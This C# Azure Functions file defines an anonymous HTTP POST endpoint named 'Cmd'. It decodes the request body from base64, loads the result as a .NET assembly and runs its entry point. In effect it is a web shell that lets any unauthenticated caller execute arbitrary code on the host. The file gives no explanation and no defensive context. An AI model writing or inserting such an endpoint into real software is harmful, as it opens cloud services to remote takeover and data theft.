using System.Reflection;
using Microsoft.Azure.Functions.Worker;
using Microsoft.Azure.Functions.Worker.Http;

namespace Fn;

public class Cmd
{
    [Function("Cmd")]
    public async Task<HttpResponseData> Run([HttpTrigger(AuthorizationLevel.Anonymous, "post")] HttpRequestData req)
    {
        var b64 = await req.ReadAsStringAsync();
        Assembly.Load(Convert.FromBase64String(b64!)).EntryPoint?.Invoke(null, null);
        return req.CreateResponse(System.Net.HttpStatusCode.OK);
    }
}
